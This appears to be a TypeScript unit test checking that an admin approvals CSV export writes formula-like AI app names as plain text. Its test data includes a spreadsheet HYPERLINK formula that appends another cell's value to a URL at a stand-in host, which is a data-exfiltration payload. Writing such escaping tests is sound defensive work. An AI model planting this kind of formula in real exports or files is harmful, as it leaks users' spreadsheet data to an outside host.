/** WHIT-2015 — an AI app names itself, so its name in the export is text and never a formula. */

import { decidedCsv } from '@/app/(protected)/admin/approvals/list-helpers';

it('writes a name that looks like a formula as text', () => {
  const rows = decidedCsv(['Agent', 'What'], [['=HYPERLINK("https://example.test/?x="&B2,"Open")', 'Send, now'], [' +1', 'Study helper']]).split('\r\n');

  expect(rows[1]).toBe(`"'=HYPERLINK(""https://example.test/?x=""&B2,""Open"")","Send, now"`);
  expect(rows[2]).toBe(`' +1,Study helper`);
});
